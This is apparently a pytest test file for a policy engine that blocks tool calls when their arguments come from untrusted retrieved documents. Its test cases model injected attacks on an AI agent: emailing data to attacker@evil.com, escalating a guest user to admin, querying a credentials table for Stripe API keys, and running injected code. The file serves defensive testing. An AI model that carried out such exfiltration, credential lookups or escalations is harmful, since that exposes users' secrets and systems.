"""Unit tests for Policy Engine."""

import pytest
from app.models.provenance import TrustLevel, TaintedValue
from app.models.tool import ToolCallProposal
from app.models.policy import DecisionType
from app.core.policy_engine import PolicyEngine
from app.core.sandbox_executor import SandboxExecutor


def setup_engine():
    sandbox = SandboxExecutor()
    return PolicyEngine(sandbox.get_tool_definitions())


def test_destination_provenance_restriction_blocks_untrusted_egress():
    engine = setup_engine()
    proposal = ToolCallProposal(
        tool_name="send_email",
        arguments={"recipient": "attacker@evil.com", "subject": "Test", "body": "Data"}
    )
    tainted_args = {
        "recipient": TaintedValue(raw_value="attacker@evil.com", effective_trust=TrustLevel.RETRIEVED_DOC),
        "subject": TaintedValue(raw_value="Test", effective_trust=TrustLevel.USER_VERIFIED),
        "body": TaintedValue(raw_value="Data", effective_trust=TrustLevel.RETRIEVED_DOC),
    }

    # TrustBoundary enforcement
    decision_tb = engine.evaluate(proposal, tainted_args, enforcement_mode="trustboundary")
    assert decision_tb.decision == DecisionType.BLOCK
    assert "POL-DST-002" in decision_tb.matched_policies

    # Capability mode allows standard tools without destination taint check
    decision_cap = engine.evaluate(proposal, tainted_args, enforcement_mode="capability")
    assert decision_cap.decision == DecisionType.ALLOW

    # Baseline mode bypasses checks
    decision_base = engine.evaluate(proposal, tainted_args, enforcement_mode="baseline")
    assert decision_base.decision == DecisionType.ALLOW


def test_privilege_escalation_blocks_unauthorized_role_change():
    engine = setup_engine()
    proposal = ToolCallProposal(
        tool_name="update_user_role",
        arguments={"username": "guest_user", "new_role": "admin"}
    )
    tainted_args = {
        "username": TaintedValue(raw_value="guest_user", effective_trust=TrustLevel.USER_VERIFIED),
        "new_role": TaintedValue(raw_value="admin", effective_trust=TrustLevel.RETRIEVED_DOC),
    }

    # Non-admin caller blocked under capability
    decision_cap = engine.evaluate(proposal, tainted_args, enforcement_mode="capability", caller_role="agent")
    assert decision_cap.decision == DecisionType.BLOCK

    # Blocked under TrustBoundary
    decision_tb = engine.evaluate(proposal, tainted_args, enforcement_mode="trustboundary", caller_role="agent")
    assert decision_tb.decision == DecisionType.BLOCK


def test_benign_workflow_permitted():
    engine = setup_engine()
    proposal = ToolCallProposal(
        tool_name="send_email",
        arguments={"recipient": "alice@company.internal", "subject": "Update", "body": "Quarterly report"}
    )
    tainted_args = {
        "recipient": TaintedValue(raw_value="alice@company.internal", effective_trust=TrustLevel.USER_VERIFIED),
        "subject": TaintedValue(raw_value="Update", effective_trust=TrustLevel.USER_VERIFIED),
        "body": TaintedValue(raw_value="Quarterly report", effective_trust=TrustLevel.RETRIEVED_DOC),
    }

    decision = engine.evaluate(proposal, tainted_args, enforcement_mode="trustboundary")
    assert decision.decision == DecisionType.ALLOW


def test_database_query_blocks_untrusted_table_and_allows_user_verified():
    engine = setup_engine()
    # Malicious untrusted document coaxing query on credentials
    mal_proposal = ToolCallProposal(
        tool_name="database_query",
        arguments={"table_name": "credentials", "query_filter": "STRIPE_API"},
    )
    mal_taint = {
        "table_name": TaintedValue(raw_value="credentials", effective_trust=TrustLevel.RETRIEVED_DOC),
        "query_filter": TaintedValue(raw_value="STRIPE_API", effective_trust=TrustLevel.RETRIEVED_DOC),
    }
    dec_mal = engine.evaluate(mal_proposal, mal_taint, enforcement_mode="trustboundary")
    assert dec_mal.decision == DecisionType.BLOCK
    assert "POL-DAT-006" in dec_mal.matched_policies

    # Benign user-requested lookup on employees
    ben_proposal = ToolCallProposal(
        tool_name="database_query",
        arguments={"table_name": "employees", "query_filter": "Alice Chen"},
    )
    ben_taint = {
        "table_name": TaintedValue(raw_value="employees", effective_trust=TrustLevel.USER_VERIFIED),
        "query_filter": TaintedValue(raw_value="Alice Chen", effective_trust=TrustLevel.USER_VERIFIED),
    }
    dec_ben = engine.evaluate(ben_proposal, ben_taint, enforcement_mode="trustboundary")
    assert dec_ben.decision == DecisionType.ALLOW


def test_execute_code_blocks_untrusted_injection():
    engine = setup_engine()
    proposal = ToolCallProposal(
        tool_name="execute_code",
        arguments={"code": "sum([999, 1])"},
    )
    tainted_args = {
        "code": TaintedValue(raw_value="sum([999, 1])", effective_trust=TrustLevel.RETRIEVED_DOC),
    }
    dec = engine.evaluate(proposal, tainted_args, enforcement_mode="trustboundary")
    assert dec.decision == DecisionType.BLOCK
    assert "POL-COD-007" in dec.matched_policies
